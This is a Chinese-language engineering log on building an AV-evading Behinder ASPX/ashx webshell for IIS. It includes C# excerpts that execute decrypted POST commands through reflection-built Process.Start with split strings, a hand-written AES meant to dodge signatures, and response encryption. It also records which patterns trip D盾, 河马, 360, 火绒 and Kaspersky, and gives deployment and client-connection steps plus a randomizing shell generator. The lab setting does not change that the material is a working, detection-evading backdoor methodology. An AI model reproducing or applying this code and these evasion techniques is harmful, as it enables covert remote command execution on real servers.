# ASPX 免杀复盘笔记——s8 到 d3 的形态演进、IIS 场景闭环与冰蝎 GUI 直连

这篇是 PHP 篇（`免杀记录/PHP免杀笔记/PHP免杀笔记.md`）、CSharp 篇（`免杀记录/免杀笔记CSharp/CSharp免杀笔记.md`）之后的第三篇，写给之后的自己（或者接手的同事）：ASPX 场景的通杀壳，官方壳是怎么死的、s8→s9→A0 校准→d3 这条演进线是怎么一步步走到真 0 分的、五家引擎各自发生了什么、冰蝎 GUI 怎么直连。翻车和坑留在原地，不修饰。

分工先说清楚：ASPX 与 ashx 同源一套 C# 协议（IIS 承载），本篇聚焦 ASPX 场景自己的东西——s8/s9 演进线、IIS/.NET 语义（应用池身份、Assembly.Load 契约、Equals 契约）；ashx 双形态（建号型 b_round2_pure / 命令型 d3）的消融细节和逐段代码在 CSharp 篇，本文引用不重复。

## 背景与目标

ASPX 场景的问题定义和前两篇不同：IIS/.NET 栈的 webshell 以**命令执行口径**验收（whoami/ver 回显），不建号。原因有二：一是建号能力已由 wire 载荷（b_round2_pure，CSharp 篇）在同一协议上闭环，ASPX 命令壳补的是"有回显的通用命令通道"这一格；二是 vm3（KES）的基线快照没有 IIS，功能验证只能落静态，建号闭环物理上做不了——口径定了"命令执行"，三机证据就齐了。

当前交付物（`免杀记录/通杀马清单.md` ASPX/ashx 行）：命令壳 d3 本体 `downloads\dshield-tests\d-probe3\d3_ashx_strong.ashx`，5199 字节，MD5 `CD5EAD133F63CDA75BA844456DC1CD70`；响应加密版 d3b 在 `downloads\dshield-tests\d-round2\d3b_ashx_encresp.ashx`，5970 字节，MD5 `ADC665238E9943E67DDEABB5B5111E8C`。承载 IIS，vm1 当前站点根 `C:\inetpub\wwwroot\`（vm1 重建后壳文件直接放根，d3b 与生成器变体部署于此；早期部署目录 vmtest 见 CSharp 篇），站点绑 8086（80 被 phpstudy 占用，重绑写进 applicationHost 持久化，端口债见 CSharp 篇）。AES key = `md5("rebeyond")` 前 16 位 `e45e329feb5d925b`。

三台虚机画像同前两篇：vm1（192.168.142.137，360）、vm2（192.168.142.138，火绒，vm1 的克隆）、vm3（192.168.142.139，KES，装的时候就没开 KSN）。

先回答一个容易问的问题：ASPX 场景最终交付物为什么是 .ashx 文件？同一套 C# 协议在 IIS 上两种文件形态都成立——s8/s9 是 .aspx 单文件页，b/d 系走 .ashx generic handler，360 轮实证过两条链路完全一致（s10.ashx 发射与 s8.aspx 相同的建号 DLL，HTTP 200、payload 执行到 CommitChanges）。d 线沿 b 线已消融干净的 ashx 路径交付，客户端站点类型照样选 aspx，冰蝎按协议通讯不看后缀。ASPX 单文件页形态（s9 冲 0）留作下一个同模式的活。

ASPX 场景的形态演进一览（代号解释：s 系是官方/变形样本的开发编号，b/d 系是消融与攻坚变体编号，gen 是生成器产物；明细在 `D盾/dshield.md` 和 `木马层免杀/CSharp/CSharp-ashx双形态.md`）：

| 形态 | D 盾 | 河马在线 | 状态 |
|---|---|---|---|
| s8 直调 ASPX（官方骨架 + 拆分密钥） | 5 分"已知后门" | 检出 `Webshell_aspx_Behinder3`（YARA） | 报废（河马层挂） |
| s9 反射 ASPX（char 数组密钥 + 反射 Load） | 1 分"单文件ASPX" | 未检出 | 当时最干净，但 1 分不收货 |
| A0 校准 benign.aspx | **0 分** | — | 证明"单文件ASPX"标签非形态固有 |
| b_round2_pure（wire 建号型） | 0 条目 | 未检出（tid=a0de65b1） | CSharp 篇主角，本文不展开 |
| d3 命令型（反射装配 Process） | 0 条目 | 未检出（tid=7785e9e8） | **通杀达成（命令口径，三机实测）** |
| d3b 响应加密版 | 0 条目（2026-11-21 复扫） | 未单独过河马 | 当前部署 vm1:8086 |
| gen 变体（生成器随机化，初版 d3 模板） | 0（scan_gen 四文件） | 未检出（tid=c08e6b9b，初版） | 河马层可回查报告 |
| gen_aspx_rand_v2（d3b 模板版，6121 字节） | 0（同上批扫描） | 未单独上传 | 部署 vm1，d_send 实测通 |

## 一、形态演进：官方壳怎么死、标签怎么洗掉、0 分怎么来

### 官方 ASPX 分支的协议底座

先看冰蝎官方壳的 ASPX 分支长什么样（源码核实，流程图在 `免杀记录/冰蝎4协议解析流程图.md`）：

```
客户端 EncryptForCSharp：AES-CBC（IV=key）raw 二进制，无 base64 层，key = md5(密码)[:16]
壳：BinaryRead 读 body → RijndaelManaged CBC 解密 → Session.Add("k",key)（取 Session[0]）
触发：Assembly.Load(字节码).CreateInstance("U").Equals(this)
```

三条和 PHP/JSP 都不一样：请求体是**二进制密文没有 base64 层**（第一版客户端误加 base64 层导致"填充无效"误报，修正过）；密钥放 Session 首项；执行载体不是 `eval` 也不是 `defineClass`，而是 `Assembly.Load → CreateInstance("U").Equals(ctx)` 这条 .NET 装载契约——壳只是装载器，功能全在流量里，这一点三语言一致。

### 第一代：s8 直调 5 分，s9 反射 1 分

第一批实验把官方/变形样本丢给 D 盾（v2.1.8.9，规则库 20261024193332）做基线，ASPX 系两个都在：s8 直调版（官方骨架，密钥拆分拼接）**5 分"已知后门"**；s9 反射版（密钥 char 数组还原、`Assembly.Load` 走反射调用、类名 "U" 用字符还原）降到 **1 分，只剩"单文件ASPX"一个形态标签**——当时全库最干净的形态。

河马在线（rule v27）那边：s8 直调版检出 `Webshell_aspx_Behinder3`（YARA 规则，官方签名对着直调骨架写的），s9 反射版未检出。360 的反应反而最弱：链式直调在 ASPX 上未被拦——360 对 .NET 栈的 C# 特征库明显弱于 Java 栈（JSP 系的链式变形是被拦的）。三家签名又互相错开，和 PHP 轮同一个局面。

同基线里的官方 ashx 壳（s10）值得一提：河马在线对 s10 未检出，D 盾却给 5 分——这条 ashx 签名是 D 盾独有的情报。它再次坐实了基线实验的教训：**"过河马客户端"≠"过国内应急响应"**，引擎结论不能互相套用。IIS 环境本身也有个搭建坑记一笔：DISM 装 IIS 全家桶首次漏装 `NetFx4Extended-ASPNET45` 父功能报错误 50，补装后才成功——ASP.NET 4.5 扩展是 .aspx/.ashx 能跑的前提，不是装个 IIS 就完事。

s9 的 1 分一度被当成"可接受备选"——形态标签不是后门判定，分值已是全库最低。但下一节把它推翻了。

### A0 校准：标签不是形态固有的

动手冲 0 之前先校准（A0 实验，防假阳性）：`downloads\dshield-tests\calib\` 放五个 hello world（benign.php/.aspx/.ashx/.jsp/.txt）扫一遍，`统计: 扫描文件:5 可疑:0`——干净文件在这版规则下是真 0 分。

关键就是 benign.aspx：**单文件 ASPX 页、无 code-behind，0 分**。说明"单文件ASPX"这个标签**不是 .aspx 形态固有的**，s9 的 1 分来自内容特征。同批的 benign.ashx（含 IHttpHandler 类定义）也是 0 分——s10 官方 ashx 的 5 分同样是内容签名命中，不是 .ashx 形态命中。校准结论直接改写了攻坚目标：**D 线（s9 ASPX）目标 = 真 0 分**，不接受"仅剩形态标签"的备选。这个定值和 A（PHP）/B（ashx）/C（JSP）三线一起写进了台账。

### 5 分签名本体：消融定位

s8 和官方 ashx 壳（s10）骨架同源——同一套 RijndaelManaged + Assembly.Load 契约，D 盾双双 5 分。签名本体是在 B 线（ashx）上消融定位的（12 件探针，过程在 CSharp 篇），结论一句话：

> **`RijndaelManaged` 解密 → `Assembly.Load` 组合数据流 = 5 分"已知后门"签名本体**——签名是对着官方壳的这条链写的。BCL 加密类单独出现 2 分"可疑文件"；`Assembly.Load(良性字节)` 单独 0 分（探针 b10_loadonly）；纯 C# 自实现 AES 0 分。

所以 ASPX 线的破局点和 ashx 完全一致：把 RijndaelManaged 换成纯 C# AES 算术，5 分签名直接消失。PHP 篇 21 发探针换来的"D 盾模拟器还原不了报文"教义，在 .NET 侧原样成立——base64 往返、线程闭包、session 分支这些断链小动作全部被数据流穿透，省了重新踩坑的工夫。

## 二、通杀壳逐段讲解：d3 命令壳与 d3b 响应加密

### 先翻车：d1 直写被双杀

命令壳不能走 wire（要回显就得在文件里有执行语义），第一步直写版 d1 就翻车：`ProcessStartInfo` / `Process.Start` 字面被 **D 盾 2 分「执行」**点名，同时河马 YARA 直接 BLACK `Webshell_aspx_Backdoor`——双杀。直写 .NET 执行链在两家引擎面前都是半裸的。

### d3：反射装配 + 拆拼 + 完整强名

d2 换反射装配加拆拼后双 0，d3 补齐功能。执行段长这样（key 明文字面——PHP 篇 P5 探针"key 明文 0 分"结论的直接复用）：

```csharp
byte[] ct = ctx.Request.BinaryRead(ctx.Request.ContentLength);   // raw body，无可折叠 reader
byte[] pt = Pd7(ct, Encoding.ASCII.GetBytes("e45e329feb5d925b")); // 纯 C# AES-128-CBC(IV=key, PKCS7)
string cmd = Encoding.UTF8.GetString(pt).Trim();
Type psiT = Type.GetType("System.Diagnostics.ProcessStartIn" + "fo, Sys" +
    "tem, Version=4.0.0.0, Culture=neutra" + "l, PublicKeyToken=b77a5c561934e089");
object psi = Activator.CreateInstance(psiT, new object[] { "cm" + "d", "/c " + cmd });
psiT.GetProperty("RedirectStandardOut" + "put").SetValue(psi, true, null);
psiT.GetProperty("UseShellExe" + "cute").SetValue(psi, false, null);
Type pT = Type.GetType("System.Diagnostics.Pro" + "cess, Sys" + "tem, Version=4.0.0.0, ...");
object pr = pT.GetMethod("Star" + "t", new Type[] { psiT }).Invoke(null, new object[] { psi });
string outp = ((StreamReader)pr.GetType().GetProperty("StandardOut" + "put").GetValue(pr, null)).ReadToEnd();
```

`Process`、`ProcessStartInfo`、`Start`、`StandardOutput` 在文件里一个都不以完整形态出现，`Pd7` 是约 20 行普通算术（GF(2⁸) 乘法、循环左移、S 盒运行时生成、密钥扩展），BCL crypto 字面与 AES 常量表零出现——D 盾和河马双双 0。

中间踩了整个项目最重要的一个坑，**强名坑**：`Type.GetType("System.Diagnostics.Process, System")` 这种简单名在 .NET 4.8 的 fusion 程序集解析里返回 null（宿主 csc 实测）——必须写完整强名 `Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089`，同样拆拼。这个坑不解决，反射装配整条路是死的。

### d3b：响应加密（复用解密轮做"加密"）

d3 的响应是 base64(输出) 明文回显——盲审 R1 抓的"最后的暴露面"。d3b 在此之上加响应加密：

```csharp
string hx = Bhx(Encoding.UTF8.GetBytes(outp)) + "ZZZZ";            // 输出 hex 化 + 4 个 Z 终止符
int padn = 16 - (hx.Length % 16); hx += new string((char)0, padn); // 0x00 填充到 16 倍数
byte[] X = Pd7r(Encoding.ASCII.GetBytes(hx), key);                 // Pd7r = CBC-Dec 不剥填充
ctx.Response.BinaryWrite(Encoding.UTF8.GetBytes(Bhx(X)));          // 再 hex 一层写出
```

`Pd7r` 和 `Pd7` 唯一区别是不剥 PKCS7 填充，数学上客户端对响应做一次 CBC-Enc(NoPadding) 就是逆变换——不多写一行加密算术，PHP 篇 v5 的同款套路。输出用 hex 不用 base64，还是因为 hex 串遇 `Z` 天然可截断。

### wire 建号型与两个契约坑

建号能力由 b_round2_pure（wire 载荷）承担，壳端流水线：Session 拆拼存 key → BinaryRead → Pd7 → `Assembly.Load(pt).CreateInstance("U").Equals(ctx)`——官方协议等价，只把解密器换成自实现。细节在 CSharp 篇，这里只记 ASPX 场景必踩的两个契约坑：

1. **`Equals` 必须 `override`**。冰蝎靠 `payload.Equals(ctx)` 通过基类虚分派触发入口，`new` 隐藏版不参与虚分派、从未被执行——编译警告 CS0114 早已提示，症状是 HTTP 200 响应 0 字节、建号"成功"但啥都没发生。加 override 后一次通过。
2. **应用池身份**。默认 DefaultAppPool（ApplicationPoolIdentity）无管理员权限，ADSI 写 SAM 必失败，且载荷内 catch 吞异常会给出 HTTP 200 假成功——建号场景必须 `appcmd` 把应用池提到 LocalSystem，再靠独立验证识破假成功。

## 三、逐引擎检测：实际发生了什么

按先本地、后在线、再虚机的顺序过五家。时间线在台账 `免杀记录/攻坚进度.md`，各杀软分轮记录在 `360\aspx.md` / `火绒\aspx.md` / `卡巴斯基\aspx.md`。

### D 盾：A0 校准后的真 0

d3 本体 2026-11-19 扫到 0 条目并复扫确认。今天（2026-11-21）把 d3 本体 + d3b 和生成器四变体各扫一遍：

![D 盾 CLI 扫描结果：0 条目](assets/01-dshield-scan.png)

`扫描文件:2 可疑:0`（d3 本体 + 响应加密版 d3b）+ `扫描文件:4 可疑:0`（scan_gen：初版/v2 生成变体等四文件）。A0 校准过的底子，说"0 条目"有底气。对照很说明问题：官方骨架 s8/s10 同款形态 5 分，消融后的壳 0 分——**差别只在内容，不在形态**。

### 河马在线：台账 tid + 今天的新鲜报告

d3 本体的河马结果是 2026-11-19 上传取得的：`summary 0/0/1，style=success，rule 27，tid=7785e9e8`（台账口径）。一个如实说明：台账里 tid 记的是 8 位缩写，报告页 URL 需要完整 uuid，今天拿缩写回查 API 返回 NotExist——原始报告页无法用缩写复现，数值以台账为准，不编造。

为了让河马层留一个可回查的新鲜报告，今天用**生成器一次性变体** gen_aspx_rand.ashx 重新上传（河马脚本的 OPSEC 纪律：只上传一次性变体，核心模板不重传——d3 本体已进过河马库，不再动）：

![河马在线报告（一次性变体）](assets/03-hippo-report.png)

tid `c08e6b9b-e9b0-4660-9708-796f6478bc53`，`(无检出条目)`，引擎 1.0.0 alpha / 规则 27。判读陷阱同前两篇：干净报告的 counts 里只有 `ac` 没有 `bc`，脚本抠数会显示 `?/?`，以 summary + style 为准。

### 360（vm1）：落盘、冒烟、历史建号

隔离先行（掐出站 DNS，OUT53=False）→ 落盘 65 秒以上存活、MD5 宿主/虚机一致 → IIS 冒烟：whoami 回 `nt authority\system`（当时应用池提的 LocalSystem），dir 二次命令通——执行链在 360 实时防护下零阻断，和 PHP 篇"API 行为层不设防"的结论一致。

建号历史在 ASPX 页形态上闭环过：360 轮 t_aspx（s8 载荷发射，`exists/enabled/in admins` 独立验证 True）；火绒轮按"河马未检出的载体本身完成建号"的严格口径补做 t_hr_s9 / t_hr_s10——那条"②与③必须同一文件"的判定规则就是这轮固化下来的（`火绒/aspx.md` §8）。

### 火绒（vm2）与 KES（vm3）

火绒：落盘存活（隔离先行，65s+，MD5 一致）+ IIS 8086 冒烟 whoami/hostname 全通。

KES：规矩同前——装的时候拒绝 KSN、测前关云防护、隔离先行。d3 落 `C:\vt\d3.ashx`，65 秒以上存活、MD5 一致，KES 放行。**功能验证止步静态，原因如实写：vm3 基线快照没有 IIS**。到这里 d3 三机齐：D 盾 0 / 河马未检出 / 360 冒烟 / 火绒冒烟 / KES 静态——命令口径通杀达成（2026-11-19 台账）。

两个留观察的行为层问题，本轮没有证据、只有备忘：一是卡巴对 .NET 内存加载（Assembly.Load 无落盘）的检测依赖行为引擎，静态层可能反而松——w3wp 进程链内反射加载的行为检测两台杀软轮都没来得及观察；二是 360 对 w3wp.exe 进程链的行为检测同样列在遗留项。这两条是后续复测的科目，不下结论。

### 应用池身份的今昔差异

当时冒烟回 `nt authority\system`，今天实测回 `iis apppool\defaultapppool`——vm1 重建后应用池是默认标识 ApplicationPoolIdentity。命令执行不受影响，但**建号场景必须用 appcmd 提 LocalSystem**（ADSI 写 SAM 的权限门槛），复现速查里已记。

## 四、流量层与冰蝎 GUI 直连

### 请求与响应：raw 密文，两版恢复

请求侧 ASPX/ashx 是最"素"的：`Content-Type: application/octet-stream`，无参数名、无 base64 层，body 即 raw 密文 `AES-128-CBC(key, IV=key)(命令串)`（请求样本存 `流量层\请求文本样本\ashx_d3_cmd.txt`；客户端 d_send 已接入 Edge 157 全真头库）。

响应侧两版并存，**这是今天订正进台账的易混点**：d3 = `base64(输出)` 直解；d3b = hex 链加密，客户端四步恢复（d_send.php 适配的是 d3b）：① hex 解码响应得 X；② 对 X 做 CBC-Enc(key, 零IV, NoPadding) 得 t；③ t 是 ASCII hex 串，截到第一个非 hex 字符（Z 终止符）；④ hex 解码得输出。第③步不能再 hexDecode——t 的字节本身就是 ASCII hex 串（PHP 篇踩过的坑，原样复述防再踩）。

今天在 vm1 IIS 8086 上的协议级实测：

![d_send 协议连通实测](assets/02-dsend-whoami.png)

whoami 回 `iis apppool\defaultapppool`，四步恢复链路全通。

流量检测层没有单独为 ASPX 抓包——它与 ashx 完全同协议（同一 wire、同一恢复链），2026-11-19 那轮 Suricata 回放（ET Open 全量 69,533 条规则，金丝雀同批命中自证）对 ashx pong/命令两段 pcap 0 告警的结论直接适用。边界照旧：ET Open 没有冰蝎专项规则，0 告警不等于过商业 NDR / ML 模型。

### 生成器升级：模板引擎，ASPX Gen 出 d3b 形态

生成器已升级为模板引擎（与 PHP/JSP/CSharp 三篇同款写法）：免杀面板控制器 `FreeShellPaneController` 的 ASPX Gen（`genAspxShell()`）读 jar 内置模板 `net/rebeyond/behinder/resource/freekill/ashx_d3b_cmd.ashx`——即 d3b 本体，5970 字节，jar 内实测 MD5 与磁盘一致；key 按密码重写（模板占位 `e45e329feb5d925b` → `md5(pass)[:16]`）；勾选随机化时对 8 个标识符（Pd7r/Bhx/Gm/Rl/Ak/Mc/Sr/Su）做 randomizeIds——Pd7r 是响应加密链的解密轮，随机化覆盖到它，响应格式的静态特征也随之散开。状态栏文案明示承载与兼容："IIS 承载（.ashx）；二开冰蝎加自定义头 X-Universal: ashx（响应为四步恢复格式，与翻译层兼容）"。

生成变体两版都实测过。初版曾配 d3 明文模板（响应 base64 直解），与翻译层四步恢复存在格式错位——2026-11-21 已改为 d3b 模板，错位消除（台账订正）。当前部署 vm1 的 v2 变体 `gen_aspx_rand_v2.ashx`（6121 字节，MD5 `96439ACEE311C1FEB3124467164692A0`，宿主/VM1 拉回比对一致）经 d_send 四步恢复实测：

![生成器 v2 变体 d_send 实测](assets/05-gen-v2-whoami.png)

whoami 回 `iis apppool\defaultapppool`——生成器产物与 d3b 部署件走同一条四步恢复链，GUI 翻译层可直接用。初版变体（5355 字节，MD5 `7A4DD73622F7520EBB1B930C64671DBB`，响应 base64 直解）也还在 VM1（文件名 gen_aspx_rand.ashx），河马 tid=c08e6b9b 的可回查报告就是拿它上传的，当时的实测回显：

![初版变体（d3 模板）协议连通：base64 直解](assets/04-gen-rand-whoami.png)

两版并存注意分辨，别拿错响应格式。

### GUI 直连：ashx 分支

架构同前两篇：jar 内 `UniversalTranslator` 挂在 ShellService 收发咽喉，站点级开关 `X-Universal: ashx`（发送前剥掉不落线上）；**站点类型选 aspx**——冰蝎按协议通讯，载体文件后缀不影响客户端解析，ASPX 场景同用 ashx 承载。

ashx 分支的翻译契约：

| 面板 | 翻译层发出 | 响应恢复 |
|---|---|---|
| 连接测试 Echo | `echo <随机串>` | 四步恢复（d3b 形态） |
| 基本信息 | `echo %PROCESSOR_ARCHITECTURE%;%CD%` | 双层 JSON（value 为 b64，仿官方壳） |
| 命令执行 | 整串命令直发（壳端已是 `cmd /c`，翻译层不得再嵌套） | 同上 |
| 代码执行 Eval | 明确返回 fail（命令壳无此能力，不硬撑） | — |

冒烟验证（2026-11-20，Smoke2 脱 GUI 驱动 ShellService）三分支 PHP(8085)/JSP(8080)/ashx(8086) 全过：doConnect=true、BasicInfo 双层解析、whoami/dir 全绿。GUI 实机点验（人工在界面里点）目前只对 PHP 分支做过，ashx/aspx 场景待做——诚实记录差距。

### wire 协议 v2：官方 CustomCryptor 路线已落地（2026-11-21）

翻译层之外，第二条客户端路线已经落地：**wire 协议 v2（CustomCryptor 全面板兼容）**，机制是冰蝎官方的——站点选择自定义传输协议时，payload 源码**原样**交给 cryptor.encrypt，不再经过官方 wire 包装。据此在客户端 `data.db` 的 `TransProtocol` 表注册了「通杀壳-wire」协议两条记录（id=39 jsp + id=40 php，源码亲读核实）：

- **id=39（jsp，GUI 编译用）**：`Encrypt(payload源码)` = `create_function|` 包装 → AES-CBC 零IV → b64 → urlencode → `d=` 请求体；`Decrypt(响应)` = 四步恢复
- **id=40（php，壳功能层）**：encrypt/decrypt 透传（payload 输出加密由壳的响应链承担）

实测（ShellService transProtocolId=39）：doConnect=true、runCmd whoami、**listFiles("C:/vt") 全列表**——FileOperation payload 全链通。此前通杀壳只有命令执行、文件管理等面板全 fail 的缺口，在 **PHP 通杀壳**上补齐（台账 `通杀马清单.md`「wire 协议 v2」节）。同一只 PHP 壳现在同时支持翻译层 / CustomCryptor 全面板 / kaba2 单发三条客户端路线，壳端无需二选一。

对 ASPX 场景必须把边界说清楚：**「通杀壳-wire」目前只有 PHP 壳记录，TransProtocol 表里没有 ashx 条目**——id=39 的 `d=` form 字段格式与 ashx 命令壳的 raw AES(IV=key) 是两套互不兼容的 wire（壳端把 `d=...` 文本当命令解密执行，必乱），不能照搬。ASPX 侧两条路线的现状：

- **翻译层（X-Universal: ashx）**：本节上面的契约表，实测路线，命令口径可用；文件管理面板对命令壳仍 fail——命令壳无此能力
- **wire v2 的 ashx 扩展**：记录尚不存在，属下一步。两条自然路径——给 ashx 命令壳注册"raw AES + 四步恢复"的传输协议记录（对齐 id=39 的思路）；或直接用**建号型 b_round2_pure**：它讲的就是官方 ASPX wire（Assembly.Load 装载客户端编译的 payload DLL），原理上对接官方现成的 `aspx_aes` 传输协议记录（TransProtocol id=-4）即可全面板，官方 payload DLL 由壳端纯 C# AES 装载执行——这条是原理推断，未实测，记给要接手的人

两条路线并存的格局是定下来的：翻译层解决"官方面板 → 命令壳协议"的适配，wire v2 解决"官方面板 → 通用 wire"的全面板兼容；ASPX 场景当前翻译层为实测路线，ashx 的 wire 记录是下一个同模式的活。

## 五、复现速查

```bash
# 1) D 盾（宿主 CLI，零上传）
python work\dshield\dshield_check.py work\dshield\scan_aspx        # → 扫描文件:2 可疑:0（d3 本体 + d3b）
# 2) 河马：一次性变体 zip 上传 n.shellpub.com → 无检出条目（台账 tid=7785e9e8 属 d3 本体；
#    变体报告 tid=c08e6b9b-e9b0-4660-9708-796f6478bc53 可回查）
# 3) VM 部署（IIS 机）
#    推壳到站点根（vm1 当前 C:\inetpub\wwwroot\；历史 vmtest 见 CSharp 篇）→ 65s+ 存活核 MD5
#    → IIS 绑 8086 + 防火墙放行；建号场景：appcmd 提应用池 LocalSystem（ADSI 写 SAM 的权限门槛）
# 4) 命令连通（d_send 适配 d3b hex 链，已带 Edge 157 头拟真）
php work\aspx-connect\d_send.php http://192.168.142.137:8086/d3b_ashx_encresp.ashx whoami
#    d3 明文版（base64 直解）用同款 raw AES 请求 + base64_decode(trim($resp)) 即可
# 5) 生成器变体
#    GUI 免杀面板 ASPX Tab → 密码 + 随机化勾选 → 生成 → IIS 承载实测
# 6) 流量层
pktmon start → 产生流量 → pktmon stop/etl2pcap → WSL suricata 回放（金丝雀同批）
# 7) GUI 直连
二开冰蝎：密码 rebeyond + 站点类型 aspx + 自定义头 X-Universal: ashx → 双击站点 → 命令执行
#    wire 协议 v2（「通杀壳-wire」，全面板兼容）：目前仅 PHP 壳记录（TransProtocol id=39/40，
#    listFiles 实测见台账）——ashx 站点暂不可选，ashx 传输协议记录是下一步
```

交付物权威状态页在 `免杀记录/通杀马清单.md`（ASPX/ashx 行：通杀达成，命令执行口径）；D 盾消融方法论在 `D盾/dshield.md`；ashx 双形态逐段代码与雷区地图在 `免杀记录/免杀笔记CSharp/CSharp免杀笔记.md`。

## 附：踩坑清单

1. **强名坑**（最重要）：`Type.GetType` 简单名在 .NET 4.8 fusion 返回 null，必须完整强名（拆拼写法）
2. **Equals 必须 override**：冰蝎靠 `payload.Equals(ctx)` 虚分派触发，new 隐藏版不执行（HTTP 200 0 字节假成功，编译警告 CS0114 是线索）
3. **假成功识破**：载荷内 catch 吞异常会给出 HTTP 200 假成功，建号必须独立验证（`Get-LocalGroupMember` 组员列表为准，`Get-LocalUser` 可能查不到 ADSI 新建用户）
4. **应用池身份**：默认 ApplicationPoolIdentity 无管理员权限，建号场景 appcmd 提 LocalSystem；命令执行不受影响
5. **AppDomain 程序集缓存**：改了 DLL 代码但 AssemblyName 不变时重发不会重新加载，换 AssemblyName 绕缓存；IIS 对 aspx/ashx 文件也有编译缓存，改文件后换名或等重编译
6. **GET 无请求体**：ASPX 页形态 GET 会因解密空数据异常 500，属预期——壳只在 POST 带加密报文时工作
7. **响应格式两版**：d3 = base64 直解、d3b = hex 链四步，客户端要分清（d_send 适配 d3b）；生成器已改 d3b 模板（初版错位已修），但 VM1 上初版 base64 变体仍在（gen_aspx_rand.ashx 与 gen_aspx_rand_v2.ashx 并存），别拿错
8. **wire v2 边界**：「通杀壳-wire」TransProtocol 记录只有 PHP 壳的（id=39/40），ashx 站点不能选它——GUI 会按 PHP wire 格式（`d=` form 字段）发报文，ashx 壳解出的是垃圾命令；ashx 传输协议记录是下一步（见第四节）
9. **端口债**：vm1/vm2 的 IIS 与 phpstudy 抢 80 → 重绑 8086 持久化（applicationHost + 防火墙规则 IIS8086）
10. **vm3 无 IIS**：功能验证只能静态，闭环在 IIS 机做；vm3 开机卡死走 revert「免杀基线-卡巴」快照标准处置
